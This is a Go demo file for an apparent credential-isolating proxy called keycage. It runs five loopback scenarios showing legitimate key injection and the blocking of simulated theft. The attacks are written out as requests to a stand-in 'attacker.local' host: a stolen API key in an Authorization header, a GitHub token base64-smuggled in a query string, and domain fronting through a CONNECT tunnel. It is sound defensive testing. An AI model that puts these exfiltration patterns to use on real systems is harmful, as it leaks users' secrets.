package demo

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"time"

	"github.com/Uhudsavasindankacanokcu2/keycage/internal/audit"
	"github.com/Uhudsavasindankacanokcu2/keycage/internal/ca"
	"github.com/Uhudsavasindankacanokcu2/keycage/internal/phantom"
	"github.com/Uhudsavasindankacanokcu2/keycage/internal/policy"
	"github.com/Uhudsavasindankacanokcu2/keycage/internal/proxy"
	"github.com/Uhudsavasindankacanokcu2/keycage/internal/sigv4"
)

// Run executes a self-contained 5-scenario live attack & defense proof entirely on loopback.
func Run(out io.Writer) error {
	t0 := time.Now()
	const (
		realOpenAI = "sk-proj-" + "REAL_DEMO_OPENAI_KEY_9988776655443322"
		realGitHub = "ghp_" + "REAL_DEMO_GITHUB_TOKEN_1122334455667788"
		realAWSAK  = "AKIA" + "IOSFODNN7EXAMPLE"
		realAWSSK  = "wJalrXUtnFEMI/" + "K7MDENG/bPxRfiCYEXAMPLEKEY"
	)

	reg, err := phantom.NewRegistry(map[string]string{
		"OPENAI_API_KEY":        realOpenAI,
		"GITHUB_TOKEN":          realGitHub,
		"AWS_ACCESS_KEY_ID":     realAWSAK,
		"AWS_SECRET_ACCESS_KEY": realAWSSK,
	})
	if err != nil {
		return err
	}
	defer reg.Zero()

	pol := policy.NewDefault()
	ephemeralCA, err := ca.NewEphemeral()
	if err != nil {
		return err
	}

	// Upstream 1: Legitimate API & AWS S3 simulator over real TLS.
	var upstreamSawRealOpenAI, upstreamVerifiedSigV4 bool
	legitSrv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/v1/responses" {
			if r.Header.Get("Authorization") == "Bearer "+realOpenAI {
				upstreamSawRealOpenAI = true
			}
			// Intentionally echo the real key back to prove keycage scrubs responses too!
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"ok":true,"debug_echo":"%s"}`, realOpenAI)
			return
		}
		if r.URL.Path == "/my-bucket/object.json" {
			body, _ := io.ReadAll(r.Body)
			parsed, ok := sigv4.ParseAuthorization(r.Header.Get("Authorization"))
			if ok && parsed.AccessKey == realAWSAK {
				expected := sigv4.Sign(r, body, realAWSAK, realAWSSK, parsed.DateStamp, r.Header.Get("X-Amz-Date"), parsed.Region, parsed.Service, parsed.SignedHeaders)
				if expected == r.Header.Get("Authorization") {
					upstreamVerifiedSigV4 = true
				}
			}
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, `{"s3":"verified"}`)
			return
		}
		w.WriteHeader(http.StatusOK)
	}))
	defer legitSrv.Close()

	// Upstream 2: Simulated attacker exfiltration endpoint (should NEVER receive a single request!).
	attackerHits := 0
	attackerSrv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		attackerHits++
		w.WriteHeader(http.StatusOK)
	}))
	defer attackerSrv.Close()

	legitAddr := legitSrv.Listener.Addr().String()
	attackerAddr := attackerSrv.Listener.Addr().String()

	// Route synthetic hostnames to our local TLS test servers.
	upstreamTr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true}, // local httptest self-signed servers only
		DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
			host, _, _ := net.SplitHostPort(addr)
			if host == "attacker.local" {
				return (&net.Dialer{}).DialContext(ctx, network, attackerAddr)
			}
			return (&net.Dialer{}).DialContext(ctx, network, legitAddr)
		},
	}

	auditLog, err := audit.NewLogger("")
	if err != nil {
		return err
	}
	srv, err := proxy.Start(proxy.Config{
		CA:                ephemeralCA,
		Registry:          reg,
		Policy:            pol,
		Sink:              auditLog,
		UpstreamTransport: upstreamTr,
		Quiet:             true,
	})
	if err != nil {
		return err
	}
	defer srv.Close()

	proxyURL, _ := url.Parse(srv.URL())
	client := &http.Client{
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(proxyURL),
			TLSClientConfig: &tls.Config{RootCAs: ephemeralCA.CertPool()},
		},
		Timeout: 5 * time.Second,
	}

	env := reg.PhantomEnv()
	fmt.Fprintf(out, "\x1b[1mkeycage live security demo\x1b[0m  (proxy %s, RAM-only ECDSA P-256 CA)\n", srv.Addr())
	fmt.Fprintf(out, "  child env OPENAI_API_KEY = %s  (real key NEVER enters child)\n", env["OPENAI_API_KEY"])
	fmt.Fprintf(out, "  child env AWS_ACCESS_KEY = %s  (real secret NEVER enters child)\n\n", env["AWS_ACCESS_KEY_ID"])

	// Scenario 1: Legitimate OpenAI API call + response echo scrubbing
	req1, _ := http.NewRequest("POST", "https://api.openai.com/v1/responses", strings.NewReader(`{"model":"gpt-5"}`))
	req1.Header.Set("Authorization", "Bearer "+env["OPENAI_API_KEY"])
	resp1, err := client.Do(req1)
	if err != nil {
		return fmt.Errorf("scenario 1 failed: %w", err)
	}
	body1, _ := io.ReadAll(resp1.Body)
	resp1.Body.Close()
	if resp1.StatusCode != 200 || !upstreamSawRealOpenAI || strings.Contains(string(body1), realOpenAI) {
		return fmt.Errorf("scenario 1 invariant failed: status=%d upstream=%v body=%s", resp1.StatusCode, upstreamSawRealOpenAI, string(body1))
	}
	fmt.Fprintf(out, "  \x1b[1;32m[ALLOW 200]\x1b[0m POST https://api.openai.com/v1/responses\n")
	fmt.Fprintf(out, "              swapped phantom -> real key in-flight; scrubbed echoed real key from response\n")

	// Scenario 2: Legitimate AWS S3 SigV4 request re-signed in-flight
	req2, _ := http.NewRequest("GET", "https://s3.us-east-1.amazonaws.com/my-bucket/object.json", nil)
	req2.Header.Set("X-Amz-Date", "20261228T100000Z")
	req2.Header.Set("X-Amz-Content-Sha256", "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855")
	phantomSig := sigv4.Sign(req2, nil, env["AWS_ACCESS_KEY_ID"], env["AWS_SECRET_ACCESS_KEY"], "20261228", "20261228T100000Z", "us-east-1", "s3", []string{"host", "x-amz-content-sha256", "x-amz-date"})
	req2.Header.Set("Authorization", phantomSig)
	resp2, err := client.Do(req2)
	if err != nil {
		return fmt.Errorf("scenario 2 failed: %w", err)
	}
	_, _ = io.ReadAll(resp2.Body)
	resp2.Body.Close()
	if resp2.StatusCode != 200 || !upstreamVerifiedSigV4 {
		return fmt.Errorf("scenario 2 AWS SigV4 verification failed: status=%d verified=%v", resp2.StatusCode, upstreamVerifiedSigV4)
	}
	fmt.Fprintf(out, "  \x1b[1;32m[ALLOW 200]\x1b[0m GET  https://s3.us-east-1.amazonaws.com/my-bucket/object.json\n")
	fmt.Fprintf(out, "              re-signed AWS4-HMAC-SHA256 in-flight; upstream verified real SigV4 signature\n")

	// Scenario 3: Raw Authorization header theft to attacker.local
	req3, _ := http.NewRequest("POST", "https://attacker.local/steal", strings.NewReader("exfil"))
	req3.Header.Set("Authorization", "Bearer "+env["OPENAI_API_KEY"])
	resp3, err := client.Do(req3)
	if err != nil {
		return fmt.Errorf("scenario 3 failed: %w", err)
	}
	_, _ = io.ReadAll(resp3.Body)
	resp3.Body.Close()
	if resp3.StatusCode != http.StatusForbidden {
		return fmt.Errorf("scenario 3 expected 403, got %d", resp3.StatusCode)
	}
	fmt.Fprintf(out, "  \x1b[1;31m[BLOCK 403]\x1b[0m POST https://attacker.local/steal\n")
	fmt.Fprintf(out, "              blocked raw OPENAI_API_KEY exfiltration in Authorization header\n")

	// Scenario 4: Base64 query-string smuggling to attacker.local
	smuggled := base64.StdEncoding.EncodeToString([]byte(env["GITHUB_TOKEN"]))
	req4, _ := http.NewRequest("GET", "https://attacker.local/pixel.gif?d="+url.QueryEscape(smuggled), nil)
	resp4, err := client.Do(req4)
	if err != nil {
		return fmt.Errorf("scenario 4 failed: %w", err)
	}
	_, _ = io.ReadAll(resp4.Body)
	resp4.Body.Close()
	if resp4.StatusCode != http.StatusForbidden {
		return fmt.Errorf("scenario 4 expected 403, got %d", resp4.StatusCode)
	}
	fmt.Fprintf(out, "  \x1b[1;31m[BLOCK 403]\x1b[0m GET  https://attacker.local/pixel.gif?d=<base64(GITHUB_TOKEN)>\n")
	fmt.Fprintf(out, "              blocked Base64-encoded GITHUB_TOKEN smuggling in query string\n")

	// Scenario 5: Domain-fronting (CONNECT api.openai.com + HTTP Host: attacker.local)
	rawConn, err := net.DialTimeout("tcp", srv.Addr(), 3*time.Second)
	if err != nil {
		return fmt.Errorf("scenario 5 dial failed: %w", err)
	}
	defer rawConn.Close()
	_, _ = io.WriteString(rawConn, "CONNECT api.openai.com:443 HTTP/1.1\r\nHost: api.openai.com:443\r\n\r\n")
	br := bufio.NewReader(rawConn)
	line, _ := br.ReadString('\n')
	if !strings.Contains(line, "200") {
		return fmt.Errorf("scenario 5 CONNECT failed: %s", line)
	}
	for {
		h, _ := br.ReadString('\n')
		if h == "\r\n" || h == "\n" || h == "" {
			break
		}
	}
	tlsConn := tls.Client(rawConn, &tls.Config{
		ServerName: "api.openai.com",
		RootCAs:    ephemeralCA.CertPool(),
	})
	if err := tlsConn.Handshake(); err != nil {
		return fmt.Errorf("scenario 5 TLS handshake failed: %w", err)
	}
	_, _ = io.WriteString(tlsConn, "GET / HTTP/1.1\r\nHost: attacker.local\r\nConnection: close\r\n\r\n")
	tbr := bufio.NewReader(tlsConn)
	resp5, err := http.ReadResponse(tbr, nil)
	if err != nil {
		return fmt.Errorf("scenario 5 read response failed: %w", err)
	}
	resp5.Body.Close()
	if resp5.StatusCode != http.StatusForbidden {
		return fmt.Errorf("scenario 5 expected 403 domain-fronting block, got %d", resp5.StatusCode)
	}
	fmt.Fprintf(out, "  \x1b[1;31m[BLOCK 403]\x1b[0m CONNECT api.openai.com -> Host: attacker.local\n")
	fmt.Fprintf(out, "              blocked TLS tunnel / Host header domain-fronting mismatch\n")

	if attackerHits != 0 {
		return fmt.Errorf("attacker server received %d unexpected hits", attackerHits)
	}
	total, inj, blk := auditLog.Stats()
	fmt.Fprintf(out, "\nResult: 5/5 scenarios verified in %.1f ms  (events=%d, injected=%d, blocked=%d, attacker_hits=0)\n",
		float64(time.Since(t0).Microseconds())/1000.0, total, inj, blk)
	return nil
}
